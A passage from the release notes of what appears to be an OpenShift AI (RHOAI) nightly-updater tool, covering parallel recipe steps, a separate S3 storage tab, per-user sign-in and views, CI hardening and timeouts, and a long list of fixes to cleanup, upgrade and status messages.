  PatternFly writes them: an ellipsis there marks only omitted or
  truncated text. The step messages of every Environment, Recipes and
  Status operation lost theirs too. ESLint now fails on a frontend string
  that ends with one.
- **Recipes set up what every feature needs in one step.** A recipe run
  had a prerequisites step per feature (What Pipelines needs, What MLflow
  needs, What Models needs, ...), each with its own operator installs and
  readiness wait, one after the other. One step, **What the features
  need**, right after the project, now does it for all of them at once:
  every check and dry run first, then every DataScienceCluster component,
  every missing operator (cert-manager, Connectivity Link, the Red Hat
  build of Kueue), waited for together, and one wait until everything is
  ready. Each component is still recorded for its own feature, so the
  Environment tabs' Clean up turns it back as before. Kueue's component
  is still turned on late, by **What distributed workloads need**; with no
  `models.exposure`, **What the model's access needs** adds what the
  resolved way needs after the MaaS step. A run recorded by an earlier
  version resumes with the new steps, keeping the components it turned on.
- **Recipe steps that do not depend on each other run at the same time.**
  After RHOAI, the DataScienceCluster, the project and what the features
  need (still one after another), the features run in lanes side by side,
  at most three steps at once: S3 storage, the pipeline server and the
  workbench; MLflow and its samples; the model registry; and serving as
  one lane (Models as a Service, the model's access, the model, its MaaS
  publication and the playground, which share Connectivity Link and the
  gateway). Distributed workloads come after every other feature, as the
  dashboard's Kueue setting changes how workbenches and models are
  created, and Dashboard Dev stays last. The review's time estimate is the
  longest chain of steps instead of their sum. The Recipes page shows
  "4 of 17 steps done; running: Pipeline server, MLflow, Models as a
  Service", each running step with its own progress; Stop becomes **Stop
  after the running steps** while several run: they finish and nothing
  else starts. A failure starts no more steps either: the running ones
  finish, then the run ends failed, naming the first failed step with its
  message and every other one that failed. Each step keeps its own 15
  minutes. Resume runs every step that did not end well, also for a run
  recorded by an earlier version. While a run ends after a failure or
  Stop, the card says so at once ("Pipeline server failed: ... No other
  step starts; Models as a Service finishes first, then the run stops").
  The project step ends only once OpenShift lists the new project among
  your data science projects (its project list lags by about a second),
  so the steps that start right after it find it.
  A refusal for any feature (a GitOps-managed DataScienceCluster, an
  operator that cannot be installed, a dry run the API server rejects)
  now stops the step for all of them, before any change (one exception:
  the Kuadrant CR of a Connectivity Link the step installs itself can be
  dry-run only after that install). The MaaS tab
  shows a Connectivity Link and Kuadrant CR the step installed as this
  tool's ([RUNBOOK §5.1](RUNBOOK.md#51-environment-recipe-runs-resume-interrupted-sign-in-again)).

- **The S3 storage has its own Environment tab.** It was part of the
  Pipelines tab; it is the cluster's, and other features can use it too,
  so it now has an **S3 storage** tab (`?tab=storage`, no project picker)
  with its health, endpoint, keys, admin UI login, **Migrate storage**,
  **Delete old storage**, **Repair**, **Delete S3 storage** and its own
  **Set up S3 storage**, and a row of its own on the Overview. The
  Pipelines tab shows the storage's health only, with **Open S3
  storage**, and while a migration is needed a short alert that points
  there. **Set up Pipelines** still sets the storage up first when it is
  missing; **Show issue** for the storage, from either row, opens the S3
  storage tab. **Clean up Pipelines** now deletes only pipeline servers:
  the S3 storage goes only with **Delete S3 storage** or **Clean up
  everything**. A recipe project's "holds what this tool did not create"
  confirmation says that only Notebooks, InferenceServices,
  LLMInferenceServices, PersistentVolumeClaims and Pods are listed, and anything else in the project is deleted with it. While an
  earlier version's storage still holds the data, the S3 storage, its
  SeaweedFS part, the Pipelines tab and both Overview rows all read
  **Migration needed**, and only the S3 storage tab offers **Migrate
  storage**. No API or permission changed.
- **Every RHOAI user can sign in, and sees what is theirs.** oauth-proxy's
  sign-in gate is now "may `get` `auths.services.platform.opendatahub.io`",
  which RHOAI grants to its Auth CR's allowed groups (by default every
  OpenShift user); before, only users who could list pods in
  `redhat-ods-operator` got in. Cluster-admins see everything as before.
  Everyone else gets a reviewed cluster summary (new `GET /api/summary`:
  the updater's version, RHOAI's version, channel and phase, the installed
  and newest nightly build, the DataScienceCluster and its components),
  Build Explorer, and the Environment page for their own projects, read
  with their own token. Every other read answers 403 `admin_only`; a GET
  route nobody classified is admin-only, and a test fails until it is
  classified ([SECURITY.md](SECURITY.md#per-user-views-500)). Their Help
  dialog describes only the pages they can open, with no update or upgrade
  steps. The README shows these pages
  ([Not a cluster-admin?](README.md#not-a-cluster-admin-what-you-see)).
- `GET /api/user/permissions` reports `role`: `admin` or `user`.
- `GET /api/operation` gives a user who is not a cluster-admin only
  `{running, label, startedAt}`: never who started it or what it acts on.
- The projects list (`GET /api/resources/projects`) comes from the
  OpenShift projects API with the user's own token, for everyone; the
  Playground and MLflow samples status read with the user's own token
  (the Playground's projects are the user's only), and a user who is not a
  cluster-admin gets `GET /api/resources/status?project=` for one of their
  projects, read with their token.
- A refusal of a read made with the user's own token is
  `forbidden_for_user` ("your account may not see this"), never the
  ServiceAccount's "re-apply the template" hint.
- CI: every job has a timeout. GitLab: 20 minutes for the test jobs, 30
  for the image builds, 10 for the crane, installer and release-notes
  jobs; GitHub: 20 minutes per job, 45 for the release job. The crane jobs
  take crane v0.22.1 from its release tarball, checked against its
  SHA-256, instead of `go install` from a Go cache that a branch pipeline
  could write, right before `crane auth login`. GitHub checkouts no longer
  keep the token in `.git/config` (`persist-credentials: false`).
- Internal, CI only: GitLab pulls Docker Hub images (the job images and the
  Containerfile's golang and node bases) through the group's Dependency Proxy
  instead of `mirror.gcr.io`, whose shared quota failed job image pulls on
  2026-11-24 and 2026-12-01 ("toomanyrequests: Quota exceeded"), the
  v5.0.0-rc.2 tag pipeline among them. The images stay pinned by digest; a
  project variable `DOCKER_HUB` still points a fork elsewhere.
- Internal, CI only: faster pipelines with every check kept. The image
  jobs (`build-main`, `release-build`) start with the test jobs and only
  build a tarball; the publish jobs wait for every test job (on a tag also
  the release guard) and the build, so nothing is pushed unless all of
  them passed. The docs, chart and script checks run in two jobs instead
  of four (`checks`, `script-tests`), since each job waited about two
  minutes for its runner. Tag pipelines only read the Go caches. The npm
  cache is restored again: without a key prefix GitLab named it after the
  lock file's path, and the runner refused to restore a key with a `/`.
  The race tests run the shared fake API servers in memory (no TLS, no
  sockets) and split `pkg/cluster` over up to four processes
  (`scripts/test-go.sh`).
- The CI jobs' checks are Makefile targets, so they run the same way
  locally: `make ci-go` (gofmt, `go mod verify`, `go vet`, the race tests,
  govulncheck; GitHub's `go` job runs it too, so it now verifies the
  modules as well), `make -k ci-checks`, `make -k ci-script-tests` and
  `make release-check TAG=vX.Y.Z`. The frontend targets say when
  `frontend/node_modules` is missing (`cd frontend && npm ci`) instead of
  failing on a TypeScript option.
- Internal, frontend only: ESLint reads the TypeScript types and checks
  promises (none left unhandled, none passed where nothing waits for them),
  `await` of non-promises, switch exhaustiveness and object-to-string
  conversions. The Environment page's component (`QuickResourceCreator`,
  1,011 lines) is split into its URL state, status reads, run actions and
  their requests (`frontend/src/components/environment/`), and repeated UI
  pieces (outcome alerts, the Dashboard Dev session alert, Open
  Diagnostics, Go to Status) are one component each. No change in what
  the app does.
- Internal, backend only: `pkg/cluster` (about 120 files in one package)
  is split into 20 packages under `pkg/cluster/internal/` (the API client,
  the records, the registry reads, the components, the operator
  operations, serving, the DataScienceCluster writes, Diagnostics, ...),
  each importing only the ones below it; `pkg/cluster` is a facade over
  them plus the views that combine several (CONTRIBUTING.md, "Backend
  layout"). No change in what the app does or asks the cluster for: the
  HTTP handlers are untouched, the RBAC scan's list of requests is the
  same (one user-token read is now named by its new file), the frontend
  contract fixtures are byte-identical, and every test still runs.
  `scripts/test-go.sh` runs the packages' race test binaries side by side:
  on 2 CPUs with a warm build cache the Go job's tests take about as long
  as before the split (35 s against 34 s in the CI image) and use less CPU.
- The Environment page's load failure reads "Can't load the environment",
  like every other page's ("Cannot load the environment" before).

### Fixed

- **Clusters installed by Jenkins or ods-ci, whose RHOAI Subscription is not
  named rhods-operator, showed "No Subscription", and Update created a second
  Subscription next to theirs.** The tool now finds RHOAI's Subscription in
  `redhat-ods-operator` by its package (`spec.name: rhods-operator`), shows
  its real name, and Update, Install a different build, Re-deploy and their
  restore delete and create it again under that same name, also after a
  crash between the two (the record keeps the name while the operation is
  unfinished; an unreadable record refuses). A fresh install still
  creates `rhods-operator`. With two or more Subscriptions of the package
  the tool cannot tell which one is RHOAI's: the Status page, Diagnostics
  and recipes say so, and those operations refuse before any change until
  one is deleted. The gitops profile still reads and writes only
  `rhods-operator`, and names a Subscription of another name on its Status
  page and in Diagnostics. The ServiceAccount reads the
  Subscriptions through its existing `list`; no permission was added.
- **On RHOAI 3.7 nightlies, Update, Install a different build and Re-deploy
  were refused ("cannot check for a Dashboard Dev session"), and Dashboard
  Dev, the module causes and the hard reset could not find the module
  operators.** RHOAI 3.7 (opendatahub-operator PR 4362) deploys each module's
  operator through a PlatformModule, which now owns it in place of the
  Platform (live: dashboard-operator owned by PlatformModule dashboard). The
  tool now takes a PlatformModule controller owner as the platform's, with no
  new permission, so those operations run again when no Dashboard Dev session
  is active. Where a Deployment has several owners, its controller reference
  names the owner, as in Kubernetes.
- **The tool tells an RHOAI 3.7 cluster from API discovery:**
  `config.opendatahub.io` serves `platformmodules`. So a cluster where only
  the dashboard module is Managed, or one being upgraded, where no other
  operator is owned by a PlatformModule yet, gets the 3.7 behaviour below too.
  Discovery needs no new permission. When discovery fails, only what depends
  on the answer refuses, with the reason: Dashboard Dev Deploy, Revert of an
  operator without an owner, and the hard reset of a cluster with such an
  operator. Update, Install a different build and Re-deploy still run, and
  Diagnostics names both the Platform and the PlatformModule.
- **A webhook configuration a PlatformModule applied could be offered for
  deletion once its module's CR was gone,** although the PlatformModule
  applies it again. Such a configuration is now reported with that owner and
  never deleted automatically.
- **The DataScienceCluster hard reset on RHOAI 3.7 refuses before any change
  when a module operator is opted out with no owner.** A PlatformModule does
  not delete such an operator when its module goes, so the reset would delete
  the DSC and then wait until it timed out. The message names the operator and
  the commands that remove the opt-out and return it to its PlatformModule.
  The dashboard's operator during a Dashboard Dev session is not refused: the
  reset ends the session first, and refuses only if the operator is still
  without an owner afterwards.
- **Diagnostics told admins on RHOAI 3.7 to annotate the Platform for an
  opted-out or detached Deployment.** The fixes there now name the
  Deployment's PlatformModule (from its
  `platform.opendatahub.io/instance.name`) with the `oc annotate
  platformmodules.config.opendatahub.io` commands that set and remove the
  request, without the Platform's 10-hour resync. The version-drift check now
  also compares Deployments a PlatformModule applied, whose instance is the
  PlatformModule, not `default`.
- **Observability Clean up left behind disks the stack made after Set up
  ended.** Set up recorded the stack's disks only in the run that added the
  monitoring fields. When that run stopped waiting at 8 minutes and the
  stack finished later, a disk it made then (live: Perses's 1Gi
  `storage-data-science-perses-0`, 18 minutes after Set up's change) was
  never recorded: the tab showed it Kept, and Clean up left it. The tab now
  names such disks and offers Set up again, which records each one it proves
  the stack made: its StatefulSet, read by name, makes that disk, and its
  owners (Perses or the usage-logs LokiStack) lead to RHOAI's Monitoring CR,
  all made after this tool's change. A disk it cannot prove, such as
  Prometheus's, stays Kept, the run's logs say why, and Clean up lists it
  with the command that deletes it. A disk made again under a recorded name
  is now recorded again (the record compared counts, not names and UIDs).
  Set up again also records each disk it checked and could not prove, with
  its UID and the reason, so the tab stops offering Set up for it.
- **Observability Clean up stopped after 3 minutes and asked to run again,
  while RHOAI takes 20 to 30 minutes to remove Perses and the collectors.**
  Once Clean up removed the monitoring fields, RHOAI 3.7 deleted the
  MonitoringStack and the LokiStack at once, but kept Perses and both
  OpenTelemetryCollectors for 18 to 34 minutes, reporting them not
  configured. Clean up waited 3 minutes for them, stopped, and deleted none
  of the disks it recorded; Clean up again within that time did the same.
  It no longer waits for a stack object when the DSCInitialization no longer
  asks for its part, RHOAI's Monitoring CR reports that part not configured
  for its latest spec, and the object is not being deleted. It then deletes
  the recorded disks and Secrets no pod uses, and ends "Partly done": it
  names what RHOAI still runs, the disks a pod still uses (and certificate
  Secrets cert-manager would issue again), says RHOAI removes them later,
  and gives the `oc delete` commands that finish it now; Clean up again
  then deletes the rest. This tool never deletes RHOAI's objects itself,
  and the usage-logs LokiStack on this tool's Secret is always waited for.
- **install.sh stopped without a message on Linux** (seen on Fedora 45 with
  jq 1.8) right after resolving the image: it printed "Resolved ... to
  ...@sha256:..." and ended, changing nothing, typically with exit status
  141 (where SIGPIPE is ignored, jq fails with a write error instead).
  Reading the image's revision label, awk stopped at the label while jq
  still had output to write; jq died of SIGPIPE, and the installer's
  pipefail counted that as a failure. The registry's API seemed to give no
  answer, and the same in the `oc image info` fallback ended the script. On
  macOS the timing hid it. Every pipeline in install.sh, smoke-test.sh and
  the chart's hook scripts now reads its input to the end;
  scripts/check-pipe-readers.sh finds a reader that stops early in every
  script that sets pipefail, and a test makes jq outlast such a reader
  every time. An answer of `oc image info` that the installer cannot read
  as JSON is now a reason it names, and a failed `oc version` says why. A
  change the cluster refuses (a webhook, a quota) or a rollout that does
  not finish now says what failed; any other failure the installer does
  not check ends with one line that names the line, the function and the
  exit status (on macOS's bash 3.2, the function's first line), and says
  "Nothing was changed" while that is true. The installers of 3.0.2
  through 5.0.0-rc.2 still stop on such machines; to get past it, check
  the image's revision label yourself as the
  [UPGRADING.md FAQ](docs/UPGRADING.md#7-faq) describes, then run them with
  `ALLOW_TEMPLATE_MISMATCH=1`.
- **RHOAI's messages end as sentences before this tool's text, and the
  usage-logs tenant note is no longer a cut-off warning.** The Observability
  tab's COOVersionCompatible note ran RHOAI's message into the next sentence
  ("...the supported version line is v1.5.x RHOAI's operator could not
  read..."); it, the waiting notes and the MaaS portal's address note now end
  RHOAI's text with a period when it has none. On the MaaS tab, while usage
  logs are not set up, the default tenant's report that they are unavailable
  is expected: it is now part of the row's message, in full, instead of a
  yellow warning cut mid-word. It stays a warning once they are set up (or
  being set up), cut, when it must be, at a whole word.
- **The Components page names a component's real cause, not its generic
  Ready text.** A trainer without the JobSet Operator showed
  "ConditionNotSet: condition DeploymentsAvailable was not set during
  reconciliation", its Ready condition, which the DataScienceCluster
  mirrors. The page now also reads the component CRs (as Diagnostics does):
  when one reports Degraded=True or ProvisioningSucceeded=False with a
  message, the row shows that reason and message as RHOAI wrote them, with
  the cause and the link to Diagnostics. Any other component keeps the
  DataScienceCluster's text.
- **The Update page's checklist no longer shows a running install as a
  failure.** After Install this build on a fresh cluster, "Before you
  update" showed a red "Your update is still running. Wait for it to
  finish.", which read like a failed check. A running operation (yours,
  another tab's or a teammate's, or OLM still installing) is now a note that
  its progress is shown above and that you can start another once it
  finishes; a reason that is not a running operation (permissions, the
  session) still shows as blocking. An update that installs the operator
  on a cluster without one is now called an install in these messages, in
  the banner on other pages and on the progress card.
- **Set up again shows the publish step of a model reached through MaaS
  only.** Set up again (and Use the released image) publishes such a model
  again when its publication is missing, but the progress dialog listed
  only the steps of a model reached another way, so the publish step never
  showed. The dialog now takes how the model is reached from its status and
  shows the step once the operation runs it; a Delete's unpublish step
  shows the same way. The Use the released image dialog now says such a
  model stays published and is published again when its publication is
  missing, as Set up again's does.
- **Delete on the Models tab says when it unpublished the model first.**
  Deleting a model reached through MaaS only unpublishes it first, in the
  same operation, but the final message spoke only of the delete. It now
  starts with "Unpublished from MaaS first.", also when a later step fails.
  A Delete whose unpublish changed nothing (the model was no longer
  published) says nothing of MaaS.
- **Install refused the newest 3.7 nightly from Fetch latest.** Fetch latest
  offered `rhoai-3.7`, and Install and Update then stopped at the catalog
  check with "no channel matches the image's release", changing nothing. The
  tool expected a tag without "-ea" to carry an operator version without
  "-ea", but that image's only 3.7 operator was 3.7.0-ea.1 (on the beta
  channel). The catalog in the image now decides: the channel, and the
  operator bundle the dry run and Build Explorer read, are those of the tag's
  major.minor. When the catalog has versions of that major.minor both with
  and without the tag's own EA number, the one with it is still chosen (so
  `rhoai-3.7-ea.2` gets 3.7.0-ea.2 and `rhoai-3.7` gets 3.7.0 from a catalog
  that has both). Another major.minor is never chosen.
- **Observability Set up works on a fresh cluster.** Set up refused with
  "This RHOAI's monitoring reports no usage logs" on a new cluster where
  RHOAI's Monitoring CR had no status yet: RHOAI had not reported anything
  on it before the operators Set up installs were there, and the tool read
  that silence as "this RHOAI has no usage logs". The tool now asks RHOAI's
  own definition of the DSCInitialization (its CRD) whether it has
  spec.monitoring.usageLogs; UsageLogs conditions on the Monitoring CR still
  count when they are there, and a Monitoring CR RHOAI has not made yet no
  longer blocks Set up either. When the definition cannot be read, Set up
  refuses and says why, and changes nothing. On the Observability tab, the
  parts of a Monitoring CR without a status now read "Not deployed" before
  Set up instead of "Waiting". No new permissions.
- **A hard reset keeps its record when its delete gets no answer.** The
  delete of the DataScienceCluster cleared the record behind Finish the hard
  reset on any error, so a delete the API server applied but whose answer
  was lost (a broken connection, a timeout, a 5xx) left the
  DataScienceCluster gone with nothing to finish. Only a refusal of the
  delete (a 4xx but 408) now clears the record at once. Otherwise the delete
  asks the API server to give up after 30 seconds, and the reset reads the
  DataScienceCluster for 1 minute 30 seconds after it was sent: gone or being
  deleted, the reset goes on and waits for it. Still there and not being
  deleted after that, the reset stops and keeps its record, since the API
  server (a 504 says it may still be processing the request) may still apply
  the delete: the result says when it was read last and that this cannot be
  ruled out, and the Components page offers Dismiss while the
  DataScienceCluster stays and Finish the hard reset once it is gone.
  Unreadable, or the reset stopped, the record stays too and the result says
  the outcome is unknown and what to check. The Components page's card of a
  record whose DataScienceCluster is still there no longer says the reset
  "changed nothing".
- **Distributed workloads Set up leaves the Ray samples out while ray is
  off.** With the DataScienceCluster's ray component off, Set up offered the
  RayCluster sample ticked and the server then refused the whole setup. The
  sample checkboxes are now unticked and disabled, with the reason, and Set
  up sends no sample. While whether ray is on cannot be read, they stay as
  they are and the server decides.
- **Recipes: Resume of a run with a retired model says what will happen.**
  The Resume dialog hedged that Resume finishes "only where this tool
  already has that model", although the server knows. The run's status now
  carries Resume's own check of that model: when Resume would refuse,
  Resume is disabled with that reason (Clean up stays available); otherwise
  the dialog says what Resume does with the model. When the model cannot be
  read, the dialog keeps the general note.
- **The model registry tab no longer offers Set up while the cluster does
  not serve the ModelRegistry API.** Right after the component is enabled,
  the API can be missing for a while; the status read took the 404 for "no
  registry" and offered Set up, which then refused. The read now checks the
  API group's discovery document when it finds no registry and, when the
  API is not served, gives Set up's own reason, which disables Set up. A
  discovery read that fails gives no reason.
- **Old-storage messages name the action the page has.** Messages of the
  old storage's removal said "Run Remove old storage again", but the
  Storage tab's action is Delete old storage; they now say so.
- **Dashboard Dev no longer offers a Deploy the server refuses.** While the
  session panel showed a state Deploy refuses (RHOAI updated during the
  session, the operator at 0 replicas from an older version's pause, an
  opt-out made outside Dashboard Dev, a session that cannot be read),
  Deploy and the "Deploy ... again" link stayed enabled and the deploy then
  failed. The state read now carries Deploy's own refusal, the same rule
  Deploy checks, and both controls are disabled with that reason; Revert to
  default stays available. An installed release that cannot be read is not
  shown as a reason (Deploy still checks it).
- **Clean up usage logs no longer says "Nothing was changed." when its
  first write may have been applied.** The DSCInitialization patch that
  removes the monitoring fields (and marks them put back) said nothing
  changed for any failure, also a timeout or a 5xx after which the
  operator may already be deleting the stack. It now says so only when the
  API server refused the patch; otherwise it says the outcome is not known
  and that Clean up again checks and continues.
- **The user IDs and MaaS portal settings no longer say "Nothing was
  changed." inside a larger outcome.** Record user IDs, the MaaS portal,
  and putting either back run at the end of MaaS Set up, Clean up MaaS and
  Clean up usage logs, after those changed things; a failure there still
  ended with "Nothing was changed.". It now speaks of that setting only:
  not changed when the API server refused the write, and "may or may not
  have been changed; the MaaS tab shows it" when the write got no answer.
- **Dashboard Dev Revert to default and Deploy no longer say nothing changed
  after they changed something.** Revert restores the workload opt-outs of
  this tool's old PR flow and scales a paused operator back up before it
  returns the operator to the Platform; Deploy restores those opt-outs
  before it opts the operator out. When the next step failed, both still
  said "Nothing was changed" (or "No changes were made."). They now name
  what they changed before the failure, and when the operator patch got no
  answer they say its outcome is not known instead.
- **Remove leftover keys no longer says "Nothing was changed." after it
  removed access keys.** It removes a user's access keys before the user;
  when deleting the user then failed, the message still said nothing was
  changed. It now says the keys are removed (or may be, when SeaweedFS did
  not answer), and says "Nothing was changed." only when no delete was sent
  or the first one was refused. Secure S3 storage reports the same.
- **The Connectivity Link warning names Upgrade Connectivity Link only when
  the tab offers it.** Below the MaaS docs' minimum, the warning (and
  Publish's refusal) said "Upgrade Connectivity Link does it" also when the
  part offered no such action (a Subscription that approves by hand, is
  managed by Argo CD, is not named as the docs name it, or a catalog whose
  channels cannot be read). They now say that a cluster-admin upgrades it,
  and why this tool does not. Publish's refusals (Connectivity Link 1.4.0,
  and two or more subscriptions on 1.4.x) take that from the same check as
  the tab, so they no longer name the action when the catalog has no
  channel of 1.5 or later or its package cannot be read (rc.2).
- **MaaS Change limit, Change who can use them and Set to the lowest
  priority no longer claim "unchanged" after a write that may have been
  applied.** When the write of this tool's subscription failed without an
  answer that proves it was refused (a timeout, a 5xx, a lost connection),
  the outcome said the limit or priority was unchanged, or "Nothing was
  changed.". It now says the outcome is unknown, that the MaaS tab shows
  the current value once it reads it again, and (for the limit and the
  priority) that running it again is safe. A refusal by the API server
  still says nothing changed.
- **A run whose field-ownership move got no answer no longer says "Nothing
  was changed".** Before its dry runs, a run moves this tool's own
  field-ownership record of an object it created to server-side apply, a
  real write. When that write failed with a timeout, a 5xx or a lost
  answer, the run still ended "Nothing was changed.", although the record
  may have moved. It now says that this tool changed no configuration and
  that whether it moved that record is unknown, naming the object. A
  refusal of the move still says nothing changed. This covers every run
  that checks its objects this way: MaaS (Set up, publish, Change who can
  use them, the limit, Change database), models and the inference gateway,
  S3 storage, pipeline servers and usage logs.
- **MaaS Change who can use them finishes when it is run again.** When it
  wrote the subscription and then failed to write the access policy
  (MaaSAuthPolicy rhoai-nightly-updater-access), it said "run it again to
  finish", but a rerun compared only the subscription's audience, stopped
  at "already", and the access policy kept its old subjects. A rerun now
  compares both objects with the chosen audience and writes both. The
  failure says who the subscription is for now, and whether the access
  policy was not changed or its outcome is unknown.
- **Publish is not offered on Connectivity Link 1.4.x while others'
  subscriptions exist.** Below the MaaS docs' minimum (1.5), Publish
  refuses while MaaS has other subscriptions (a caller in two or more can
  hang), but the rows still offered it. Unpublished rows now carry the
  same reason, and Publish is disabled with it.
- **Publish is not offered for a model without the usage flag.** A chat
  model set up by an earlier version (its vLLM runs without
  `--enable-force-include-usage`) had a MaaS row that warned "Publish
  refuses it until then" next to an enabled Publish, which then refused.
  Publish is now disabled with that reason: set the model up again on the
  Models tab first.
- **Clean up MaaS is not offered while it would refuse.** The MaaS tab
  offered Clean up MaaS while others used the platform (their model
  references, subscriptions or access policies), while someone else had
  turned MaaS on, or while modelsAsAService was set by someone else since
  setup; the clean-up then refused with "Nothing was deleted.". The MaaS
  status now applies the clean-up's own checks and Clean up MaaS is
  disabled with its reason. A check that cannot be read gives no reason;
  the clean-up checks again.
- **The test sign-in is not offered while its namespace is being deleted.**
  Set up soon after a Clean up that deleted namespace
  `rhoai-nightly-updater-keycloak` was offered and then refused. The status
  now shows the operator part as waiting with the same reason, and Set up
  is disabled with it.
- **Finish setting up the test sign-in is not offered for a realm an
  earlier build imported.** Such a realm (test users named
  `rnu-kc-<kind>`) is refused by Set up, which asks for a Clean up first,
  but the MaaS tab still offered to finish setting it up. The status now
  gives the same reason and the action is disabled with it.
- **The test sign-in is not offered while MaaS has no access policy.** Right
  after MaaS Set up, with no model published, the MaaS tab offered Set up
  the test sign-in, which then refused ("publish a model through MaaS
  first"). The test sign-in's status now counts MaaS's access policies, as
  Set up does, with the signed-in admin's own token, and Set up is disabled
  with the same reason. A count that cannot be read gives no reason; Set up
  checks again.
- **Delete model is not offered for a model published on the MaaS tab.**
  The Models tab offered Delete model for a model published to Models as a
  Service from the MaaS tab, and the delete then refused ("Unpublish it on
  the MaaS tab first; nothing was deleted."). The status now gives that
  reason for such a model and the menu item is disabled with it. A model set
  up through MaaS only keeps Delete model, which unpublishes it first.
- **Recreate with the standard name waits for the S3 storage, as Set up
  does.** A pipeline server with the earlier name (`nightly-dspa`) offered
  Recreate with the standard name while the S3 storage was not ready, the
  data of an earlier version still waited for Migrate storage, or the
  storage was not secured; the run refused each time before deleting
  anything. The link is now disabled in those states, and the alert says
  why with the same words as Set up.
- **Migrate storage is not offered while the old storage's server does not
  run.** With the earlier version's SeaweedFS or MinIO in namespace `minio`
  stopped (or gone), the S3 storage tab offered Migrate storage, which then
  refused at once, and its banner said the pipeline servers kept working on
  the old storage. The status now gives the run's own reason (one rule for
  both), Migrate storage is disabled with it, and the banner says that
  pipeline servers on the old storage cannot reach their artifacts while its
  server is not running.
- **A project recipe's Clean up finishes while MLflow is not deployed
  (rc.2).** A run that added MLflow sample data could not be cleaned up once
  MLflow was removed from the cluster: Clean up starts with the sample data,
  stopped there and removed nothing, by anyone. When MLflow is not deployed
  (its CR read succeeded and found none), Clean up now skips the sample data
  with "MLflow is not deployed on this cluster, so this run's sample data
  cannot be reached and was not checked. Nothing was removed here.", writes
  the same line to the activity log, and removes the other parts (it does
  not say what became of MLflow's own data, which it does not read; an
  earlier rc.2 build said it was deleted with MLflow); its preview lists the
  sample data as "cannot be reached while MLflow is not deployed; skipped".
  MLflow that is not ready, being deleted, without an address, or that
  cannot be read still stops Clean up before anything is removed, and Clean
  up stays disabled then.
- **A project recipe's Resume and Clean up are offered only when they can
  run, and MLflow's reasons are worded for the user (rc.2).** Resume was
  offered while the user could no longer run a step of the run (Resume
  checks every step again, done ones too, and refused the whole run); it is
  now disabled with the steps refused and why. Clean up was offered while
  MLflow could not take the removal of the run's sample data, which Clean up
  removes first, so it removed nothing; it is now disabled with why. A
  failed or stopped run no longer says "Resume tries again" for MLflow
  sample data (the card says next to Resume whether it can), and a Clean up
  says "Clean up again once MLflow is available" instead of Resume. A user
  who is not a cluster-admin now reads "MLflow is not deployed on this
  cluster. A cluster-admin sets it up." instead of "Set it up first. A
  cluster-admin sets this up.", no added "A cluster-admin sets this up." for
  MLflow that is not ready or being deleted, and no "MLflow link above" that
  their page does not show. A failed MLflow read on the recipe's step shows
  its error with Try again instead of "Checking whether MLflow is
  available." for good. Another member's unfinished run now says
  "Whoever started it (a member of this project) or a cluster-admin can
  resume it or clean it up." instead of "Ask them".
- **A project recipe's Resume is disabled when no step it would run can be
  set up (rc.2).** A failed run whose only remaining step was MLflow sample
  data, with MLflow not deployed, said "Resume cannot set up MLflow sample
  data now. MLflow is not deployed on this cluster. A cluster-admin sets it
  up." and still offered Resume, which could only fail again. Resume is now
  disabled, with that line as why, when every step not yet done cannot be
  set up now; it stays offered when at least one of them can, or while what
  decides one is still being checked.
- **A project recipe's Clean up can close a run whose parts are all
  skipped (rc.2).** A run that set up only MLflow sample data, with MLflow
  removed since, offered Clean up, but its dialog showed "This removes
  from <project>:" over an empty list and kept its Clean up disabled, so the
  run could never be cleaned up. When nothing is left to remove and every
  part is skipped, the dialog now says "Nothing can be removed from
  <project> right now: each part below is gone or cannot be reached. Clean
  up checks them again when it runs: if one can be removed by then, it stops
  and asks you to review Clean up again; otherwise it skips them and
  finishes, so it is no longer offered for this run." and its Clean up runs.
- **A project recipe's Clean up removes only what its dialog listed
  (rc.2).** The dialog lists what Clean up removes and what it leaves
  unchanged, but the Clean up then removed whatever it found: a part shown
  as skipped or unchanged that became removable before or while it ran
  (MLflow back, with the run's sample data) was removed although the user
  was told it stays. The dialog now sends what it listed (`confirmRemove`;
  an empty list when nothing is removed). Clean up checks again under the
  project's lock and refuses with 409, nothing changed, when another part
  would now be removed ("What Clean up would remove in <project> changed
  since you reviewed it. Open Clean up again to review it. Nothing was
  changed."), and a step outside the list that becomes removable while the
  Clean up runs stops before it removes anything ("This part became
  removable after you reviewed Clean up, so this run stopped before
  removing it. Open Clean up again to review it."). A request without
  `confirmRemove` (an earlier client) is handled as before.
- **A project recipe's finished run tells what the run did (rc.2).** A run
  that succeeded said "Every part you chose is set up in <project>.", which
  read as the project's state now and stayed so after a part was removed
  (MLflow sample data once MLflow was removed). New runs now say "Every
  part you chose was set up in <project>."; runs recorded before keep their
  words.
- **A project recipe's Clean up that skipped a part says so (rc.2).** A
  Clean up that skipped the MLflow sample data (MLflow not deployed) and
  removed the workbench ended with "Removed what this recipe set up in
  <project>.", and the skipped step showed the same green check as a
  removed part. Such a Clean up now ends with, for example, "Removed
  Workbench in <project>; skipped MLflow sample data, which this clean-up
  did not remove (its step says why)." ("Removed nothing in <project>;
  ..." when every step was skipped), and a skipped clean-up step shows a
  grey Skipped instead of Done.
- **A project recipe's S3 storage and pipeline server steps say why they
  cannot run (rc.2).** The Project S3 storage step was offered while the
  project's storage was being deleted, not this tool's, still starting or in
  need of a repair, and the run then stopped at it; it is now disabled with
  why (a repair names Repair under S3 storage, or the project's admins for an
  editor). The pipeline server step read "Already set up" for a pipeline
  server this tool did not set up or one on the cluster's shared storage,
  which its setup refuses; it now says so. A failed read shows its error
  with Try again. A run stopped at storage that is not ready now says
  whether it is still starting or needs a repair, and who runs it, instead
  of "Repair it on the Environment page". The Pipelines part no longer says
  a pipeline server can be set up on storage this tool did not create or on
  storage being deleted.
- **A project's playground is offered only while the cluster can make one
  (rc.2).** For a user who is not a cluster-admin, Set up playground and a
  project recipe's Playground step were offered while the playground's
  operator was not ready or the dashboard's Gen AI studio was missing or not
  running, which the setup refuses at once; both are now disabled with the
  admin tab's reason (an unknown state is not a reason). When the project's
  models could not be read, the Playground part said the project "needs a
  ready chat model" and the recipe step "Needs a chat model the playground
  can reach"; both now show the read's problem with Try again and claim
  nothing. A playground this tool did not set up reads "not changed" in the
  recipe instead of "Already set up". The setup's refusal for a project
  without a chat model no longer sends a project user to the Models tab:
  "Add one in the RHOAI dashboard, or ask a cluster-admin to expose one
  through the inference gateway."
- **A project's models are offered only as their project actions accept them
  (rc.2).** For a user who is not a cluster-admin, Delete was offered for a
  model published to Models as a Service (the delete refuses it); it is now
  disabled with "A cluster-admin unpublishes it first." The Deploy a model
  dialog, and a project recipe's Model choice, offered a model already in
  the project in a shape their setup refuses (not this tool's, being
